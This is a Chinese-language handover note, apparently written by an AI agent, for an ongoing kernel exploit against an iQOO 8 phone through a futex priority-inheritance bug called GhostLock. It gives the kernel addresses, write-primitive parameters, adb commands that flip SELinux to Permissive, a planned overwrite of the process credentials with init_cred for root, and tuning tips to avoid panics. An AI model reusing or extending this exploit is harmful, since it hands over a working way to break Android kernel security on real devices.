# iQOO8 GhostLock 交接文档

生成时间：2026-12-01 21:00
交接人：Little Code Sauce（原 deepseek-flash 会话已无响应）

---

## 一、目标

iQOO 8（PD2136 / V2136A，内核 `5.4.281-qgki-gad0fbbd87c1a`，BL 锁着）
用 CVE-2026-43499（GhostLock，futex PI 幽灵）拿 uid 0 临时 root。

原理：`remove_waiter()` 把 `current->pi_blocked_on = NULL` 而不是 `waiter->task->pi_blocked_on`
→ 受害者线程 W 的 `pi_blocked_on` 悬空指向栈上假 waiter
→ `sched_setattr(W, nice)` → `__sched_setscheduler` → `rt_mutex_adjust_pi(W)`
→ `rt_mutex_adjust_prio_chain` → `rb_erase` = 8 字节受控写。

---

## 二、当前设备状态

```
boot_id  = d156f53a-15be-415f-98c1-428478e08d9c
slide    = 0x1673e00000    (text_base 0xffffffd683e80000 - _text 0xffffffc010080000)
getenforce = Enforcing     (重启复原)
uid      = 2000 (shell)
load     = 31 (刚开机，dex2oat 在跑，等 10 分钟降到 5 以下再动手)
```

**地址求法**：`gl281_v5 --leak-only` → `Text base derived: 0x...` → 减 `_text`。
**规则**：每次重启后 slide 变，必须重求；`/data/local/tmp/cur_slide.txt` 里的旧值不可信。

---

## 三、已验证成立（这两天啃出来的，都有日志/反汇编支撑）

### 3.1 写原语

| 能力 | 证据 |
|---|---|
| 相0 单发写（`*(T)=1` + `*(T+8)=S` 泄漏栈地址） | 6+ 次成功，`[HIT] 泄漏到 S=...` |
| `v[]` 路径写 `selinux_state` | 3 次拿到 Permissive |
| 13 相连跑不崩 | `[DONE] 全流程结束(没炸)` |

### 3.2 关键机制修正（推翻旧结论）

```
旧结论：一个 boot 只能打一发，必须重建幽灵
新事实：幽灵可以反复用
```

**依据**：`rt_mutex_adjust_prio_chain` 在 `lock->owner == 0` 时走 `[9] if (!rt_mutex_owner(lock)) { ... return 0; }`
—— **直接 return，不执行 `task->pi_blocked_on = NULL`**。
清 `pi_blocked_on` 只发生在 `try_to_take_rt_mutex` 成功那条路径（`0x3782f4: str xzr, [x19, #2368]`），我们不经过。

**只要每发 `sr_call` 重铺 payload，同一颗幽灵能一直用。**

### 3.3 参数组合（踩过的坑）

| 变量 | 正确值 | 错误值会怎样 |
|---|---|---|
| `nice` | `(tries&1)?18:19`，`WP_PRIO=119` | 固定 18 + `WP_PRIO=139` 也行 |
| `LK_AVENRUN` | `0xffffffc012b2b658` | `0x...660` 写到 avenrun[1]，判据看 [0] 永远失败，且污染 loadavg 导致系统卡顿/断网 |
| `LK_LOGBUF_HOLE` | `0xffffffc012ab0020` | `0x12b3d920` 的 byte1=0xd9 → enforcing 打不出 0；`0x12b30008` 在 printk 缓冲中间，seq_puts 越界 panic |
| `tg` | `0x118`（uts 零区） | `0x08` 破坏 sysname → artd 3 分钟重启 |

**`LK_LOGBUF_HOLE` 的选法**：它的字节被写进 `selinux_state` 头 8 字节，要求
`byte1 == 0x00`（enforcing=0）且 `byte3 != 0`（initialized 非 0，否则 panic）。
`0x12ab0020` 的字节 `20 00 ab 12` 正好满足，而且附近很快遇 NUL，`seq_puts` 不越界。

---

## 四、卡点（未解决）

### 4.1 `saved_command_line` 写不进去

```
目标：0xffffffc012b27600（.bss，__bss_start=0x12b17a00 之后，不是 __ro_after_init）
机制：v[] 的 P = cmdline-8, C 任意
现象：32 发全败，[RD] 每发读到的都是原始 cmdline（前8=5f6675625f676f6c "log_buf_"）
      一次没崩
对比：同一个 v[] 路径写 selinux_state-8 成功
```

**已排除**：
- 不是 `__ro_after_init`（段范围 `[0x12 228e70, 0x12 2db288)`）
- 不是 `C` 的值（`LOGBUF_HOLE` 和 `uts+0x24` 两个变体都试过）
- 不是 `LK_AVENRUN` 那类偏移错（地址从符号表读的，2MB 对齐验证过）

**未排除**：
- `saved_command_line` 所在页 `0x12b27000` 可能被 `set_memory_ro()` 单独设只读（vivo 定制）
- `rb_erase` 的写落在 `cmdline+8` 而不是 `cmdline`（`parent->rb_left == node` 判错）

### 4.2 `v[]` 走 left 分支会崩

```
诊断实验：P = uts+0x110（P+0x10 = uts+0x120 = 相0 写的 S == node）
结果：[VMAP] 打完就死，没有 [h] #3
```

**说明**：`parent->rb_left == node` 成立时走 `parent->rb_left = child`，这条路径会崩。
**可能原因**：`v[2]`（tree.left）非 0 → 走"两个孩子"分支 → 解引用 `child`。`[VMAP]` 没打 `v[2]`，未验证。

**所以 `v[]` 只能走"`parent->rb_left != node`"的分支。**

---

## 五、下一步（按优先级）

### 5.1 先拿 Permissive（`sen` 相表，已验证 3 次）

```sh
# 等 load < 8 再跑
adb shell "cd /data/local/tmp && ./pr_v30 <slide> hammer sen > sen2.log 2>&1; getenforce"
```

**注意**：`sen` 也会崩（load 高时幽灵时序不准），崩了就重启再试。

### 5.2 Permissive 窗口里读 `/proc/sla`（不要碰 `/proc/pem`，那个崩过）

```sh
adb shell "ls /proc/sla/"
adb shell "cat /proc/sla/sla_tcp_stat"
adb shell "strings /proc/sla/wlan_stats | grep -E 'gh[0-9a-f]+' | head"
```

**`sen` 模式里 W 会用 `prctl(PR_SET_NAME)` 设唯一 comm（`gh<pid><tid>`）**，如果 `/proc/sla` 里有这个 comm，旁边就是 W 的 task_struct 地址。

**这是不依赖 `saved_command_line` 的 MTASK 来源。**

### 5.3 拿到 MTASK 后写 cred

`sen` 相表相3-6：

```c
if (ph == 3) { P = (USEMAIN ? MTASK : TASK) + TASK_CRED_OFF - 8; C = ICRED; }
```

`TASK_CRED_OFF = 0x848`，`ICRED = init_cred = 0xffffffc01293d4e8`。
**注意作者注释：相11/12 真正的 cred 改写"5/6 次当场重启"。**

---

## 六、文件清单

```
/root/workspace/
├── pn34.c              最新源码（pr_v30 = 它的编译产物）
├── pr_v30              1.8MB，可推设备
├── gl281_v5            求 slide 工具
├── pn35.c              ⚠️ 我改的诊断版，C=0x4141... 会崩，别用
├── pr_v31              ⚠️ 同上
├── devlogs/            全部设备日志（h3/h5/h6/h7/h8/pr/g1...）
├── vmlinux.elf         178705 符号，反汇编用
├── rtmutex_5.4.c       rtmutex 源码
└── futex_5.4.c         futex 源码

/sdcard/Download/DSH-Go/
├── pr_v30 / pr_v25 / pr_v23 ...   各版本二进制
├── pn34.c / pn33.c ...            对应源码
└── 交接_20261201.md               本文档
```

---

## 七、踩过的坑（不要再踩）

1. **`nice` 差 1**：`(tries&1)?18:19` vs `?19:18` 决定第一次是 18 还是 19，`WP_PRIO` 必须匹配
2. **`LK_AVENRUN` 差 8**：`0x...660` 是 `avenrun[1]`，判据看 `[0]`，而且污染 loadavg 让整机变卡
3. **`LK_LOGBUF_HOLE` 的字节**：byte1 必须是 0，byte3 必须非 0
4. **`abs_after` 必须短**：>1 秒会让 W 还在睡时 main 就 punch → 打到真实 PI 锁 → `raw_spin_trylock` 死循环
5. **load 高时不要跑**：刚开机 5 分钟内 load 30+，时序全乱
6. **`/proc/pem` 读了会崩**：任务链表可能已被污染
7. **`shape2` 只能打零区**：它的 enqueue 要从 `root=T` 下潜，要求 `*(T+8)` 和 `*(T+0x40)` 都是 0

---

## 八、新增确认（2026-12-01 21:20）

### 8.1 `shape2` 的零洞只能用一次（重复跑必崩的根因）

```c
shape2 的 enqueue 从 root->rb_node = T 下潜，要求 *(T+0x08) 和 *(T+0x40) 都是 0
第一次跑：两个位置都是 0 → 安全 → 写成功，但把 *(T+0x08) 写成了 S（非 0）
第二次跑（同一 boot、同一 tg）：*(T+0x08) = S → 树下潜继续 → 解引用 → panic
```

**解法：每次跑换一个零洞**

```
tg=0x118  → T+8=0x120(0)  T+0x40=0x158(0)  ✓
tg=0x120  → T+8=0x128(0)  T+0x40=0x160(0)  ✓
tg=0x130  → T+8=0x138(0)  T+0x40=0x170(0)  ✓
tg=0x140  → T+8=0x148(0)  T+0x40=0x180(0)  ✓
```

### ⚠️ 硬规则（用户确认）：每次开机只能运行一次

**不要依赖"换 tg 能跑 4 次"——理论成立，但实测风险高（其他内核状态也会被污染）。
实际规则：一次开机 = 一次执行机会。要再跑就重启设备。**

**这意味着每次跑之前必须把参数确认到 100%：**
1. slide 求对（`gl281_v5 --leak-only` 的 text base 减 `_text`，验证 2MB 对齐）
2. load < 8
3. 二进制、参数、tg 全部核对
4. 日志重定向到文件（崩了也能看半截）
5. 跑完立刻 `getenforce`

### 8.2 `.bss` 是分页保护的，不是整块可写

```
0x12b18000 页（selinux_state）        → 可写（Permissive 成功 3 次）
0x12b2b000 页（avenrun）              → 写就 panic（实测）
0x12b27000 页（saved_command_line）   → 能写不崩但内容不变（32 发）
```

**vivo 对 .bss 做了 set_memory_ro 分段保护。`.data`（init_uts_ns 所在）全部可写。**

### 8.3 稳定跑法的完整参数

```sh
./pr_v28b <slide> hammer hijack shape2 tg=0x118 benign nph=3 maxr=3
# pr_v28b = pn32.c 编译，1,843,592 字节
# 相1 写 cmdline（失败），相2 写 selinux_state（成功 → Permissive）
# benign → WP_PRIO=139，配合交替 nice 实现"一半早退一半写"
```

**实测：EXIT=0，getenforce → Permissive，设备不重启，网络正常。**

### 8.4 `/proc/sla` 没有任务表

```
sla_tcp_stat: 只有 Wlan0 InSegs/OutSegs/RetransSegs
wlan_stats:   "ysjh.c" + 全 0（未初始化的统计数组）
```

**Permissive 下能读这个目录，但内容对拿 task_struct 没有帮助。**
